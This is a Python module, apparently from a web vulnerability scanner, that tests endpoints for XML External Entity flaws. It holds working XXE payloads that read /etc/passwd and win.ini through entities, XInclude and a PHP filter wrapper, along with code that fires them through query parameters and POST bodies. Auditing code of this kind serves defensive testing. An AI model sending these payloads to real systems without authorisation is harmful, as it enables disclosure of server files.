"""
NetSpecter Enterprise XML External Entity (XXE) Active Auditor.
Identifies and probes XML-accepting endpoints, SOAP services, and XML parameters.
Audits for local file disclosure (Unix /etc/passwd, Windows win.ini), entity expansion evaluation,
and parser configuration defects across Java (Xerces), PHP (libxml), Python (lxml), and .NET.
"""

from __future__ import annotations

import logging
import re
from typing import NamedTuple
from urllib.parse import parse_qs, urlencode, urlparse, urlunparse

import httpx

from netspecter.core.models import RiskSeverity, WebFinding

logger = logging.getLogger("netspecter.web.xxe_audit")


class XxePayload(NamedTuple):
    name: str
    content: str
    expected_pattern: re.Pattern
    severity: RiskSeverity
    description: str


# Canary token to verify XML entity expansion without local filesystem reads
XXE_CANARY_TOKEN = "nspec_xxe_entity_eval_9982"

# Safe, non-destructive XXE verification payloads
XXE_PROBES: list[XxePayload] = [
    # 1. Unix System File Read (/etc/passwd)
    XxePayload(
        name="Unix File Read (/etc/passwd)",
        content=(
            '<?xml version="1.0" encoding="UTF-8"?>\n'
            '<!DOCTYPE nspec [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>\n'
            "<root><data>&xxe;</data></root>"
        ),
        expected_pattern=re.compile(r"root:.*:0:0:|daemon:.*:1:1:", re.IGNORECASE),
        severity=RiskSeverity.CRITICAL,
        description="Local system file disclosure (/etc/passwd) via external entity declaration.",
    ),
    # 2. Windows Configuration File Read (win.ini)
    XxePayload(
        name="Windows File Read (win.ini)",
        content=(
            '<?xml version="1.0" encoding="UTF-8"?>\n'
            '<!DOCTYPE nspec [<!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">]>\n'
            "<root><data>&xxe;</data></root>"
        ),
        expected_pattern=re.compile(
            r"\[extensions\]|\[fonts\]|; for 16-bit app support", re.IGNORECASE
        ),
        severity=RiskSeverity.CRITICAL,
        description="Local system configuration disclosure (win.ini) via external entity declaration.",
    ),
    # 3. Safe In-Memory Entity Evaluation (Canary Proof)
    XxePayload(
        name="Internal Entity Expansion Canary",
        content=(
            '<?xml version="1.0" encoding="UTF-8"?>\n'
            f'<!DOCTYPE nspec [<!ENTITY xxe "{XXE_CANARY_TOKEN}">]>\n'
            "<root><data>&xxe;</data></root>"
        ),
        expected_pattern=re.compile(rf"\b{XXE_CANARY_TOKEN}\b"),
        severity=RiskSeverity.HIGH,
        description="XML parser expands arbitrary DOCTYPE entities in client responses.",
    ),
    # 4. XInclude Local File Inclusion
    XxePayload(
        name="XInclude File Inclusion (/etc/passwd)",
        content=(
            '<root xmlns:xi="http://www.w3.org/2001/XInclude">\n'
            '<xi:include href="file:///etc/passwd" parse="text"/>\n'
            "</root>"
        ),
        expected_pattern=re.compile(r"root:.*:0:0:|daemon:.*:1:1:", re.IGNORECASE),
        severity=RiskSeverity.CRITICAL,
        description="XInclude element resolved local filesystem resource (/etc/passwd).",
    ),
    # 5. PHP Filter Base64 Encoding Wrapper
    XxePayload(
        name="PHP Filter Base64 File Disclosure",
        content=(
            '<?xml version="1.0" encoding="UTF-8"?>\n'
            '<!DOCTYPE nspec [<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">]>\n'
            "<root><data>&xxe;</data></root>"
        ),
        expected_pattern=re.compile(r"cm9vdD[0-9a-zA-Z+/=]{10,}", re.IGNORECASE),
        severity=RiskSeverity.CRITICAL,
        description="PHP filter wrapper returned base64-encoded local system file content.",
    ),
    # 6. Parameter Entity DTD Probing
    XxePayload(
        name="Parameter Entity DTD Probing",
        content=(
            '<?xml version="1.0" encoding="UTF-8"?>\n'
            '<!DOCTYPE nspec [<!ENTITY % xxe SYSTEM "file:///etc/passwd"> %xxe;]>\n'
            "<root><data>eval</data></root>"
        ),
        expected_pattern=re.compile(r"root:.*:0:0:|daemon:.*:1:1:", re.IGNORECASE),
        severity=RiskSeverity.CRITICAL,
        description="Parameter entity evaluation triggered external system file read.",
    ),
]

# XML Parser Error Signatures
XXE_PARSER_ERROR_PATTERNS: list[re.Pattern] = [
    re.compile(r"org\.xml\.sax\.SAXParseException", re.IGNORECASE),
    re.compile(r"javax\.xml\.stream\.XMLStreamException", re.IGNORECASE),
    re.compile(r"DOMDocument::loadXML\(\)", re.IGNORECASE),
    re.compile(r"SimpleXML.*EntityRef: expecting ';'", re.IGNORECASE),
    re.compile(r"System\.Xml\.XmlException", re.IGNORECASE),
    re.compile(r"DOCTYPE is not allowed", re.IGNORECASE),
    re.compile(r"DisallowDoctypeDecl", re.IGNORECASE),
    re.compile(r"parser error : Entity 'xxe' not defined", re.IGNORECASE),
]

XML_CANDIDATE_PARAMETERS = frozenset(
    {
        "xml",
        "data",
        "payload",
        "doc",
        "document",
        "request",
        "body",
        "config",
        "input",
    }
)


async def audit_xxe(
    client: httpx.AsyncClient,
    target_url: str,
    params: dict[str, str] | None = None,
    response_body: str = "",
) -> list[WebFinding]:
    """
    Executes non-destructive XML External Entity (XXE) audit.

    Probes XML parameter endpoints and POST routes accepting XML Content-Types.
    Returns detected WebFinding objects.
    """
    findings: list[WebFinding] = []
    parsed = urlparse(target_url)

    # 1. Parameter-based XXE Probing
    test_params: dict[str, str] = {}
    if params:
        test_params = dict(params)
    elif parsed.query:
        query_dict = parse_qs(parsed.query, keep_blank_values=True)
        test_params = {k: v[0] if v else "" for k, v in query_dict.items()}

    for param_name, orig_val in test_params.items():
        if (
            param_name.lower() in XML_CANDIDATE_PARAMETERS
            or orig_val.strip().startswith("<?xml")
            or "<" in orig_val
        ):
            for probe in XXE_PROBES:
                fuzzed_query = dict(test_params)
                fuzzed_query[param_name] = probe.content
                fuzzed_url = urlunparse(
                    (
                        parsed.scheme,
                        parsed.netloc,
                        parsed.path,
                        parsed.params,
                        urlencode(fuzzed_query),
                        parsed.fragment,
                    )
                )
                try:
                    resp = await client.get(fuzzed_url, follow_redirects=True)
                    m_match = probe.expected_pattern.search(resp.text)
                    if m_match:
                        matched_snippet = m_match.group(0)
                        findings.append(
                            WebFinding(
                                category="XML External Entity (XXE)",
                                title=f"XML External Entity Injection (XXE) in Parameter '{param_name}'",
                                severity=probe.severity,
                                endpoint=fuzzed_url,
                                parameter=param_name,
                                description=(
                                    f"Parameter '{param_name}' is vulnerable to XML External Entity (XXE) injection. "
                                    f"{probe.description} The parser executed external entity resolution without restrictions."
                                ),
                                evidence=f"Payload: {probe.name} | Matched: '{matched_snippet}' | HTTP Status: {resp.status_code}",
                                remediation=(
                                    "Disable external entity resolution (DTD / external general entities) in all XML parsers. "
                                    "For Java: setFeature('http://apache.org/xml/features/disallow-doctype-decl', True). "
                                    "For PHP: libxml_disable_entity_loader(True). For Python: use defusedxml."
                                ),
                                owasp_tag="A05:2021-Security Misconfiguration",
                                cwe_id="CWE-611",
                            )
                        )
                        return findings

                    # Check for parser exception diagnostics leak in parameter response
                    for err_pat in XXE_PARSER_ERROR_PATTERNS:
                        m_err = err_pat.search(resp.text)
                        if m_err:
                            findings.append(
                                WebFinding(
                                    category="XML External Entity (XXE)",
                                    title=f"XML Parser Configuration Leak in Parameter '{param_name}'",
                                    severity=RiskSeverity.MEDIUM,
                                    endpoint=fuzzed_url,
                                    parameter=param_name,
                                    description=(
                                        f"Parameter '{param_name}' revealed backend XML parser exception diagnostics: '{m_err.group(0)}'. "
                                        "This confirms an XML parser is processing untrusted parameter input."
                                    ),
                                    evidence=f"Parser Error: {m_err.group(0)} | HTTP Status: {resp.status_code}",
                                    remediation="Suppress verbose XML parser error messages and disable external DTD/entity processing.",
                                    owasp_tag="A05:2021-Security Misconfiguration",
                                    cwe_id="CWE-209",
                                )
                            )
                            return findings
                except Exception as e:
                    logger.debug("XXE GET probe error on %s: %s", fuzzed_url, e)

    # 2. Direct POST Body XXE Probing (if path contains xml/soap/api or content suggests XML handling)
    path_lower = parsed.path.lower()
    is_xml_route = any(
        kw in path_lower
        for kw in [
            "/xml",
            "/soap",
            "/api",
            "/feed",
            "/upload",
            "/import",
            "/service",
            ".asmx",
            ".xml",
        ]
    )
    is_xml_content = "xml" in response_body.lower() or "<?xml" in response_body

    if is_xml_route or is_xml_content:
        for probe in XXE_PROBES:
            try:
                resp = await client.post(
                    target_url,
                    content=probe.content,
                    headers={"Content-Type": "application/xml; charset=utf-8"},
                    follow_redirects=True,
                )
                m_match_post = probe.expected_pattern.search(resp.text)
                if m_match_post:
                    matched_snippet = m_match_post.group(0)
                    findings.append(
                        WebFinding(
                            category="XML External Entity (XXE)",
                            title="Direct POST XML External Entity (XXE) Injection",
                            severity=probe.severity,
                            endpoint=target_url,
                            parameter="Direct POST Body",
                            description=(
                                f"The endpoint accepts raw XML bodies and resolves external entities ({probe.name}). "
                                "An adversary can leverage this flaw to read local filesystem contents, execute SSRF attacks, "
                                "or induce XML parsing Denial of Service."
                            ),
                            evidence=f"Payload: {probe.name} | Matched: '{matched_snippet}' | HTTP Status: {resp.status_code}",
                            remediation=(
                                "Configure XML parsers to completely disallow DOCTYPE declarations and external entities. "
                                "Prefer JSON-based serialization for data transfer where feasible."
                            ),
                            owasp_tag="A05:2021-Security Misconfiguration",
                            cwe_id="CWE-611",
                        )
                    )
                    return findings

                # Also inspect for XML parser disclosure errors
                for err_pat in XXE_PARSER_ERROR_PATTERNS:
                    m = err_pat.search(resp.text)
                    if m:
                        findings.append(
                            WebFinding(
                                category="XML External Entity (XXE)",
                                title="XML Parser Diagnostic Error Disclosure",
                                severity=RiskSeverity.MEDIUM,
                                endpoint=target_url,
                                parameter="Direct POST Body",
                                description=(
                                    f"Endpoint revealed backend XML parser exception diagnostics: '{m.group(0)}'. "
                                    "This confirms an XML parser is active and may be susceptible to entity attacks if DOCTYPE is enabled."
                                ),
                                evidence=f"Parser Error: {m.group(0)}",
                                remediation="Suppress verbose XML parser error messages and enforce strict entity controls.",
                                owasp_tag="A05:2021-Security Misconfiguration",
                                cwe_id="CWE-209",
                            )
                        )
                        return findings
            except Exception as e:
                logger.debug("XXE POST probe error on %s: %s", target_url, e)

    return findings
